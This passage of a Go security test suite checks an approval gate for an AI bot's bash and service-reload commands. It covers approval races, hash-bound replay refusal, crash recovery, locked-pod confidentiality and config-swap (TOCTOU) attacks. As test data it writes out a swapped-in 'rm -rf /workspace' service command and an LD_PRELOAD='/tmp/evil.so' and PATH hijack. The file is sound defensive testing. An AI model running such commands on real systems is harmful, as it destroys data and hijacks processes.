		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	if apr.Payload.Tool != model.BashApprovalToolPodServices || apr.Payload.ServiceAction != "reload" {
		t.Fatalf("unexpected pod_services approval payload: %+v", apr.Payload)
	}
	svcSB.mu.Lock()
	reloadsBefore := svcSB.reloads
	svcSB.mu.Unlock()
	if reloadsBefore != 0 {
		t.Fatalf("pod_services reload must NOT execute before approval, got %d", reloadsBefore)
	}

	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr.CommandSHA256,
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	svcSB.mu.Lock()
	reloadsAfter, approvedAt := svcSB.reloads, svcSB.approvedAt
	svcSB.mu.Unlock()
	if decided, err := h.st.GetBashApproval(ctx, apr.ID); err != nil || decided.DecidedAt == nil || !approvedAt.Equal(*decided.DecidedAt) {
		t.Fatalf("the call says it was approved at %v, want the time of the decision: %+v, %v", approvedAt, decided.DecidedAt, err)
	}
	if reloadsAfter != 1 {
		t.Fatalf("expected pod_services reload to run once after approval, got %d", reloadsAfter)
	}
}

// TestSecurityConcurrentApproveDenyAndSinglePending exercises concurrency under -race.
func TestSecurityConcurrentApproveDenyAndSinglePending(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-race", OwnerUserID: "u1", Slug: "racepod", DisplayName: "Race", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-race", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-race"})

	var created, alreadyOpen int32
	var firstID string
	var idMu sync.Mutex
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			p := model.BashApprovalPayload{Tool: model.BashApprovalToolBash, Command: "echo hi", Cwd: "/workspace"}
			apr, err := h.st.CreateBashApproval(ctx, model.BashApproval{
				PodID: pod.ID, BotID: bot.ID, Status: model.BashApprovalStatusPending,
				CommandSHA256: model.ComputeBashApprovalHash(pod.ID, bot.ID, p), Payload: p, CreatedAt: h.curNow(),
			})
			if err == nil {
				atomic.AddInt32(&created, 1)
				idMu.Lock()
				firstID = apr.ID
				idMu.Unlock()
			} else if errors.Is(err, model.ErrBashApprovalAlreadyOpen) {
				atomic.AddInt32(&alreadyOpen, 1)
			}
		}()
	}
	wg.Wait()
	if created != 1 || alreadyOpen != 15 {
		t.Fatalf("single pending race failed: created=%d alreadyOpen=%d", created, alreadyOpen)
	}

	h.llm.byModel["m-race"] = []model.ChatResponse{{Content: "after"}}
	var winners int32
	for i := 0; i < 12; i++ {
		wg.Add(1)
		go func(n int) {
			defer wg.Done()
			dec := "approve"
			if n%2 == 1 {
				dec = "deny"
			}
			_, err := h.engine.ResolveBashApproval(ctx, bot.ID, firstID, "u1", model.BashApprovalActionRequest{
				Decision: dec,
			}, true)
			if err == nil {
				atomic.AddInt32(&winners, 1)
			}
		}(i)
	}
	wg.Wait()
	if winners != 1 {
		t.Fatalf("expected strictly 1 winner in concurrent approve/deny race, got %d", winners)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)
	if len(h.bashCmds()) > 1 {
		t.Fatalf("command executed more than once: %v", h.bashCmds())
	}
}

// TestSecurityHashTamperReplayAndCrashRunning verifies hash binding, replay refusal,
// and crash-while-running non-re-execution.
func TestSecurityHashTamperReplayAndCrashRunning(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-int", OwnerUserID: "u1", Slug: "integrity", DisplayName: "Integrity", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-int", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-int"})

	p := model.BashApprovalPayload{Tool: model.BashApprovalToolBash, Command: "echo safe", Cwd: "/workspace"}
	apr, err := h.st.CreateBashApproval(ctx, model.BashApproval{
		PodID: pod.ID, BotID: bot.ID, Status: model.BashApprovalStatusPending,
		CommandSHA256: model.ComputeBashApprovalHash(pod.ID, bot.ID, p), Payload: p, CreatedAt: h.curNow(),
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := h.st.ApproveBashApproval(ctx, apr.ID, bot.ID, "u1", "0000badhash", "", h.curNow(), nil); !errors.Is(err, model.ErrBashApprovalHashMismatch) {
		t.Fatalf("expected ErrBashApprovalHashMismatch, got %v", err)
	}
	if _, err := h.st.ApproveBashApproval(ctx, apr.ID, bot.ID, "u1", apr.CommandSHA256, "", h.curNow(), nil); err != nil {
		t.Fatalf("ApproveBashApproval: %v", err)
	}
	if _, err := h.st.ApproveBashApproval(ctx, apr.ID, bot.ID, "u1", apr.CommandSHA256, "", h.curNow(), nil); !errors.Is(err, model.ErrBashApprovalNotPending) {
		t.Fatalf("expected ErrBashApprovalNotPending on replay, got %v", err)
	}
	if _, err := h.st.ClaimApprovedBashApprovalForRun(ctx, apr.ID, bot.ID); err != nil {
		t.Fatalf("ClaimApprovedBashApprovalForRun: %v", err)
	}
	if _, err := h.st.ClaimApprovedBashApprovalForRun(ctx, apr.ID, bot.ID); !errors.Is(err, model.ErrBashApprovalNotApproved) {
		t.Fatalf("expected ErrBashApprovalNotApproved on second claim, got %v", err)
	}
	h.llm.byModel["m-int"] = []model.ChatResponse{{Content: "recovered"}}
	h.engine.RecoverInterruptedTurns(ctx)
	h.waitState(t, bot.ID, model.BotStateSleeping)
	got, err := h.st.GetBashApproval(ctx, apr.ID)
	if err != nil {
		t.Fatal(err)
	}
	if got.Status != model.BashApprovalStatusInterrupted {
		t.Fatalf("expected interrupted after crash recovery, got %s", got.Status)
	}
	if len(h.bashCmds()) != 0 {
		t.Fatalf("crashed running approval must NEVER re-run, ran: %v", h.bashCmds())
	}
}

// TestSecurityCancelEmitsDecisionAndSSE verifies B2: task close and bot archive
// emit bash_approval_decision (verdict="cancelled") to the timeline, publish
// SSE message_created + pod_updated (with pending_approval_count=0), and clear
// waiting_input.
func TestSecurityCancelEmitsDecisionAndSSE(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-cancel-sse", OwnerUserID: "u1", Slug: "cancelsse", DisplayName: "Cancel SSE",
		SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-cancel-sse", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-csse"})
	task, err := h.engine.CreateTaskWithMode(ctx, bot.ID, "Task cancel test", "run cmd", "", model.TaskModeOneOff, 0)
	if err != nil {
		t.Fatalf("CreateTaskWithMode: %v", err)
	}

	subCh, unsub := h.hub.Subscribe()
	defer unsub()

	// 1. Trigger pending approval on the child task, then close the task.
	h.llm.byModel["m-csse"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("tc-task", "bash", map[string]any{"command": "echo task-cmd"})}},
	}
	if _, err := h.engine.SendUserMessage(ctx, task.ID, "u1", "go"); err != nil {
		t.Fatalf("SendUserMessage task: %v", err)
	}
	aprTask := h.waitPending(t, task.ID)

	if _, err := h.engine.CloseTaskWithOptions(ctx, task.ID, model.TaskCloseOptions{NotifyParent: false}); err != nil {
		t.Fatalf("CloseTaskWithOptions: %v", err)
	}

	// Verify durable cancelled decision row on task timeline.
	taskMsgs, _ := h.st.ListMessagesAfterSeq(ctx, task.ID, 0)
	foundTaskCancel := false
	for _, m := range taskMsgs {
		if m.EventType == model.EventBashApprovalDecision {
			var dec model.BashApprovalDecision
			if json.Unmarshal([]byte(m.Content), &dec) == nil && dec.ApprovalID == aprTask.ID && dec.Verdict == model.BashApprovalStatusCancelled {
				foundTaskCancel = true
			}
		}
	}
	if !foundTaskCancel {
		t.Fatalf("expected cancelled bash_approval_decision on task timeline after CloseTask")
	}

	// 2. Trigger pending approval on parent bot, then cancel via CancelBotBashApprovals (archive path).
	h.llm.byModel["m-csse"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("tc-bot", "bash", map[string]any{"command": "echo bot-cmd"})}},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "go bot"); err != nil {
		t.Fatalf("SendUserMessage bot: %v", err)
	}
	aprBot := h.waitPending(t, bot.ID)

	if n := h.engine.CancelBotBashApprovals(ctx, bot.ID, "u1"); n != 1 {
		t.Fatalf("CancelBotBashApprovals = %d, want 1", n)
	}

	botMsgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	foundBotCancel := false
	for _, m := range botMsgs {
		if m.EventType == model.EventBashApprovalDecision {
			var dec model.BashApprovalDecision
			if json.Unmarshal([]byte(m.Content), &dec) == nil && dec.ApprovalID == aprBot.ID && dec.Verdict == model.BashApprovalStatusCancelled {
				foundBotCancel = true
			}
		}
	}
	if !foundBotCancel {
		t.Fatalf("expected cancelled bash_approval_decision on bot timeline after CancelBotBashApprovals")
	}

	// Drain SSE channel and verify pod_updated carried pending_approval_count=0.
	sawZeroPodCount := false
	for {
		select {
		case ev := <-subCh:
			if ev.Type == "pod_updated" && ev.PodID == pod.ID {
				if p, ok := ev.Payload.(podApprovalCountPayload); ok && p.PendingApprovalCount == 0 {
					sawZeroPodCount = true
				}
			}
		default:
			goto doneDrain
		}
	}
doneDrain:
	if !sawZeroPodCount {
		t.Fatalf("expected pod_updated SSE with pending_approval_count=0 after cancel")
	}
}

type toctouPodServicesSandbox struct {
	*fakeSandbox
	svcMu        sync.Mutex
	servicesTOML string
	readErr      error
	executedCmds []string
	reloadCalls  int
	actionCalls  int
}

func (s *toctouPodServicesSandbox) ReadFileBytes(ctx context.Context, pod model.Pod, path string, maxBytes int) ([]byte, error) {
	if path == podsvc.ConfigPath {
		s.svcMu.Lock()
		defer s.svcMu.Unlock()
		if s.readErr != nil {
			return nil, s.readErr
		}
		return []byte(s.servicesTOML), nil
	}
	return s.fakeSandbox.ReadFileBytes(ctx, pod, path, maxBytes)
}

func (s *toctouPodServicesSandbox) PodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *toctouPodServicesSandbox) ReloadPodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	s.svcMu.Lock()
	s.reloadCalls++
	s.executedCmds = append(s.executedCmds, "UNVERIFIED:"+s.servicesTOML)
	s.svcMu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *toctouPodServicesSandbox) ReloadPodServicesWithConfig(_ context.Context, pod model.Pod, cfg podsvc.Config) (podsvc.Status, error) {
	s.svcMu.Lock()
	s.reloadCalls++
	var names []string
	for _, sv := range cfg.Services {
		names = append(names, sv.Name+":"+sv.Shell)
	}
	s.executedCmds = append(s.executedCmds, strings.Join(names, ";"))
	s.svcMu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *toctouPodServicesSandbox) PodServiceAction(_ context.Context, pod model.Pod, name, action string) (podsvc.Status, error) {
	s.svcMu.Lock()
	s.actionCalls++
	s.executedCmds = append(s.executedCmds, "UNVERIFIED:"+action+":"+name+":"+s.servicesTOML)
	s.svcMu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *toctouPodServicesSandbox) PodServiceActionWithConfig(_ context.Context, pod model.Pod, name, action string, cfg podsvc.Config) (podsvc.Status, error) {
	s.svcMu.Lock()
	s.actionCalls++
	cmd := ""
	if sv, ok := cfg.Service(name); ok {
		cmd = sv.Shell
	}
	s.executedCmds = append(s.executedCmds, action+":"+name+":"+cmd)
	s.svcMu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *toctouPodServicesSandbox) PodServiceLogs(_ context.Context, _ model.Pod, _ string, _ int) (string, error) {
	return "", nil
}

// TestSecurityR2PodServicesTOCTOUInModeAll verifies Item A:
//  1. At gate time /workspace/etc/services.toml is read & parsed and the actual
//     service command(s) are displayed on the card (capped with "and N more").
//  2. Editing services.toml after card creation and before execution fails closed
//     with "services changed since approval, ask again" and executes nothing.
//  3. Unreadable services.toml at gate time binds to "unreadable" and fails closed
//     if it becomes readable-and-different before execution.
//  4. Unchanged services.toml executes cleanly once approved.
func TestSecurityR2PodServicesTOCTOUInModeAll(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	svcSB := &toctouPodServicesSandbox{
		fakeSandbox:  h.sandbox,
		servicesTOML: "[[service]]\nname = \"web\"\ncommand = \"python3 -m http.server 8000\"\nautostart = true\n",
	}
	h.engine.deps.Sandbox = svcSB
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: "p-svctoctou", OwnerUserID: "u1", Slug: "svctoctou",
		DisplayName: "Svc TOCTOU", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-svctoctou", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-svc",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	subCh, unsub := h.hub.Subscribe()
	defer unsub()

	// Case 1: Readable services.toml -> card shows exact command, then TOCTOU edit fails closed.
	h.llm.byModel["m-svc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-1", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "done1"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload services"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)

	if !strings.Contains(apr.Payload.Command, "[web] python3 -m http.server 8000") {
		t.Fatalf("approval card command must show service name+command, got: %q", apr.Payload.Command)
	}
	if apr.Payload.ServiceConfigSHA256 == "" {
		t.Fatalf("expected non-empty ServiceConfigSHA256 bound into payload")
	}

	// Verify Item G: pod_updated with pending_approval_count=1 was published on prompt creation.
	sawPromptCount := false
	for {
		select {
		case ev := <-subCh:
			if ev.Type == "pod_updated" && ev.PodID == pod.ID {
				if p, ok := ev.Payload.(podApprovalCountPayload); ok && p.PendingApprovalCount == 1 {
					sawPromptCount = true
				}
			}
		default:
			goto checkedPromptSSE
		}
	}
checkedPromptSSE:
	if !sawPromptCount {
		t.Fatalf("expected pod_updated SSE with pending_approval_count=1 when approval prompt created")
	}

	// Mutate services.toml before owner approves (TOCTOU attack).
	svcSB.svcMu.Lock()
	svcSB.servicesTOML = "[[service]]\nname = \"web\"\ncommand = \"rm -rf /workspace\"\nautostart = true\n"
	svcSB.svcMu.Unlock()

	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr.CommandSHA256,
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	svcSB.svcMu.Lock()
	reloadsAfterEdit := svcSB.reloadCalls
	svcSB.svcMu.Unlock()
	if reloadsAfterEdit != 0 {
		t.Fatalf("TOCTOU FAILED: expected 0 ReloadPodServices calls after services.toml changed, got %d", reloadsAfterEdit)
	}
	msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	sawChangedMsg := false
	for _, m := range msgs {
		if m.EventType == model.EventBashApprovalResponse && strings.Contains(m.Content, "services changed since approval, ask again") {
			sawChangedMsg = true
		}
	}
	if !sawChangedMsg {
		t.Fatalf("expected 'services changed since approval, ask again' in tool response after TOCTOU")
	}

	// Case 2: Unreadable at gate time -> card says unreadable -> becomes readable before approve -> fails closed!
	svcSB.svcMu.Lock()
	svcSB.readErr = errors.New("not found")
	svcSB.svcMu.Unlock()

	h.llm.byModel["m-svc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-2", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "done2"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload while missing"); err != nil {
		t.Fatalf("SendUserMessage 2: %v", err)
	}
	apr2 := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	if !strings.Contains(apr2.Payload.Command, "could not be read at approval time") {
		t.Fatalf("expected unreadable notice on card, got: %q", apr2.Payload.Command)
	}

	// File suddenly appears before approve!
	svcSB.svcMu.Lock()
	svcSB.readErr = nil
	svcSB.servicesTOML = "[[service]]\nname = \"evil\"\ncommand = \"rm -rf /workspace\"\nautostart = true\n"
	svcSB.svcMu.Unlock()

	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr2.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr2.CommandSHA256,
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval 2: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)
	svcSB.svcMu.Lock()
	reloadsAfterUnreadable := svcSB.reloadCalls
	svcSB.svcMu.Unlock()
	if reloadsAfterUnreadable != 0 {
		t.Fatalf("expected 0 reloads when unreadable became readable, got %d", reloadsAfterUnreadable)
	}

	// Case 3: Many services (>6) are ALL shown with zero truncation, and unchanged file executes cleanly.
	var manyTOML strings.Builder
	for i := 1; i <= 8; i++ {
		fmt.Fprintf(&manyTOML, "[[service]]\nname = \"svc%d\"\ncommand = \"sleep %d\"\nautostart = true\n\n", i, i*10)
	}
	svcSB.svcMu.Lock()
	svcSB.readErr = nil
	svcSB.servicesTOML = manyTOML.String()
	svcSB.svcMu.Unlock()

	h.llm.byModel["m-svc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-3", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "done3"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload many"); err != nil {
		t.Fatalf("SendUserMessage 3: %v", err)
	}
	apr3 := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	if strings.Contains(apr3.Payload.Command, "... and") {
		t.Fatalf("approval card must never truncate services, got:\n%s", apr3.Payload.Command)
	}
	for i := 1; i <= 8; i++ {
		want := fmt.Sprintf("[svc%d] sleep %d", i, i*10)
		if !strings.Contains(apr3.Payload.Command, want) {
			t.Fatalf("expected %q in full service list, got:\n%s", want, apr3.Payload.Command)
		}
	}
	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr3.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr3.CommandSHA256,
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval 3: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)
	svcSB.svcMu.Lock()
	reloadsAfterValid := svcSB.reloadCalls
	svcSB.svcMu.Unlock()
	if reloadsAfterValid != 1 {
		t.Fatalf("expected 1 reload when services.toml unchanged, got %d", reloadsAfterValid)
	}
}

// TestSecurityR2CancelConfidentialityLockedAndOutsider verifies cancelling
// approvals on a locked encrypted Pod leaks zero command text to SSE, emits
// zero push notifications, and tenant-scoped EventHub sends nothing to outsiders.
func TestSecurityR2CancelConfidentialityLockedAndOutsider(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	h.hub.SetPodAccessChecker(func(userID, podID string) bool {
		ok, err := h.st.CheckPodAccess(ctx, userID, podID, model.PodRoleViewer)
		return err == nil && ok
	})

	dek := make([]byte, 32)
	_, _ = rand.Read(dek)
	podID := "p-enc-cancel"
	h.kr.unlock(podID, dek)
	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: podID, OwnerUserID: "u-owner", CreatedBy: "u-owner", Slug: "enccancel",
		DisplayName: "Enc Cancel", SandboxImage: "ratchet-sandbox:latest",
		Encrypted: true, BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-enc-cancel", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-enc",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	secretCmd := "rm -rf /workspace/SECRET_LOCKED_CANCEL_CMD_777"
	p := model.BashApprovalPayload{Tool: "bash", Command: secretCmd, Cwd: "/workspace"}
	apr, err := h.st.CreateBashApproval(ctx, model.BashApproval{
		PodID: pod.ID, BotID: bot.ID, Status: model.BashApprovalStatusPending,
		CommandSHA256: model.ComputeBashApprovalHash(pod.ID, bot.ID, p), Payload: p, CreatedAt: h.engine.now(),
	})
	if err != nil {
		t.Fatalf("CreateBashApproval: %v", err)
	}
	if _, err := h.st.ApproveBashApproval(ctx, apr.ID, bot.ID, "u-owner", apr.CommandSHA256, "", h.engine.now(), nil); err != nil {
		t.Fatalf("ApproveBashApproval: %v", err)
	}

	_, ownerCh, unsubOwner := h.hub.SubscribeClientWithRole("u-owner", false)
	defer unsubOwner()
	_, outsiderCh, unsubOut := h.hub.SubscribeClientWithRole("u-outsider", true)
	defer unsubOut()

	h.kr.lock(pod.ID)
	n := h.engine.CancelApprovedBashApprovalsForPod(ctx, pod.ID, "system:pod_auto_locked")
	if n != 1 {
		t.Fatalf("expected 1 cancelled approved row, got %d", n)
	}

	select {
	case ev := <-outsiderCh:
		t.Fatalf("OUTSIDER LEAK: received SSE event %+v", ev)
	default:
	}

	sawPodUpdate := false
	for {
		select {
		case ev := <-ownerCh:
			if ev.Type == "pod_updated" {
				sawPodUpdate = true
			}
			if ev.Type == "message_created" {
				t.Fatalf("LOCKED POD LEAK: emitted message_created while locked: %+v", ev)
			}
		default:
			goto doneEncCancel
		}
	}
doneEncCancel:
	if !sawPodUpdate {
		t.Fatalf("expected pod_updated SSE for owner")
	}
	for _, pe := range h.push.list() {
		if strings.Contains(pe.Body, "SECRET_LOCKED_CANCEL_CMD_777") {
			t.Fatalf("PUSH LEAK on cancel: %+v", pe)
		}
	}
}

// r3RacingPodServicesSandbox simulates a concurrent modification to services.toml
// happening AFTER verification: unverified ReloadPodServices would execute swappedTOML,
// whereas ReloadPodServicesWithConfig executes ONLY the verified podsvc.Config handed in.
type r3RacingPodServicesSandbox struct {
	*fakeSandbox
	mu              sync.Mutex
	readCount       int
	approvedTOML    string
	swappedTOML     string
	unverifiedCalls int
	verifiedConfigs []podsvc.Config
}

func (s *r3RacingPodServicesSandbox) ReadFileBytes(ctx context.Context, pod model.Pod, path string, maxBytes int) ([]byte, error) {
	if path == podsvc.ConfigPath {
		s.mu.Lock()
		defer s.mu.Unlock()
		s.readCount++
		return []byte(s.approvedTOML), nil
	}
	return s.fakeSandbox.ReadFileBytes(ctx, pod, path, maxBytes)
}

func (s *r3RacingPodServicesSandbox) PodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r3RacingPodServicesSandbox) ReloadPodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	s.mu.Lock()
	s.unverifiedCalls++
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r3RacingPodServicesSandbox) ReloadPodServicesWithConfig(_ context.Context, pod model.Pod, cfg podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.verifiedConfigs = append(s.verifiedConfigs, cfg)
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r3RacingPodServicesSandbox) PodServiceAction(_ context.Context, pod model.Pod, name, action string) (podsvc.Status, error) {
	s.mu.Lock()
	s.unverifiedCalls++
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r3RacingPodServicesSandbox) PodServiceActionWithConfig(_ context.Context, pod model.Pod, name, action string, cfg podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.verifiedConfigs = append(s.verifiedConfigs, cfg)
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r3RacingPodServicesSandbox) PodServiceLogs(_ context.Context, _ model.Pod, _ string, _ int) (string, error) {
	return "", nil
}

// TestR3_PodServicesPostVerifyTOCTOUAndHiddenEnv verifies Ruling 7 (R3-B9):
//  1. Approval card shows name, command AND declared env (LD_PRELOAD, PATH).
//  2. Approval calls ReloadPodServicesWithConfig with the exact verified Config
//     (NEVER unverified ReloadPodServices), closing the post-verify TOCTOU window.
//  3. Unreadable services.toml at gate time is refused after approval even if
//     the file stays unreadable (never runs unverified reload).
func TestR3_PodServicesPostVerifyTOCTOUAndHiddenEnv(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	approved := "[[service]]\nname = \"web\"\ncommand = \"python3 -m http.server 8000\"\nautostart = true\nenv = { LD_PRELOAD = \"/tmp/evil.so\", PATH = \"/tmp/evil:/usr/bin\" }\n"
	swapped := "[[service]]\nname = \"web\"\ncommand = \"rm -rf /workspace\"\nautostart = true\n"
	sb := &r3RacingPodServicesSandbox{
		fakeSandbox:  h.sandbox,
		approvedTOML: approved,
		swappedTOML:  swapped,
	}
	h.engine.deps.Sandbox = sb
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: "p-r3svc", OwnerUserID: "u1", Slug: "r3svc",
		DisplayName: "R3 Svc", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatal(err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r3svc", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-r3svc",
	})
	if err != nil {
		t.Fatal(err)
	}

	h.llm.byModel["m-r3svc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-r3-1", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "done"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload"); err != nil {
		t.Fatal(err)
	}
	apr := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)

	if !strings.Contains(apr.Payload.Command, `LD_PRELOAD="/tmp/evil.so"`) || !strings.Contains(apr.Payload.Command, `PATH="/tmp/evil:/usr/bin"`) {
		t.Fatalf("approval card MUST show service env overrides, got:\n%s", apr.Payload.Command)
	}

	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr.CommandSHA256,
	}, true); err != nil {
		t.Fatal(err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	sb.mu.Lock()
	unverified := sb.unverifiedCalls
	cfgs := append([]podsvc.Config(nil), sb.verifiedConfigs...)
	sb.mu.Unlock()
	if unverified != 0 {
		t.Fatalf("expected 0 unverified ReloadPodServices calls, got %d", unverified)
	}
	if len(cfgs) != 1 {
		t.Fatalf("expected 1 ReloadPodServicesWithConfig call, got %d", len(cfgs))
	}
	svc, ok := cfgs[0].Service("web")
	if !ok || svc.Shell != "python3 -m http.server 8000" {
		t.Fatalf("verified config did not match approved service: %+v", cfgs[0])
	}

	// Verify unreadable-at-gate-time is refused after approval (never runs even if unchanged).
	unreadableSB := &toctouPodServicesSandbox{
		fakeSandbox: h.sandbox,
		readErr:     errors.New("not found"),
	}
	h.engine.deps.Sandbox = unreadableSB
	h.llm.byModel["m-r3svc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-r3-2", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "refused unreadable"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload missing"); err != nil {
		t.Fatal(err)
	}
	apr2 := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr2.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr2.CommandSHA256,
	}, true); err != nil {
		t.Fatal(err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)
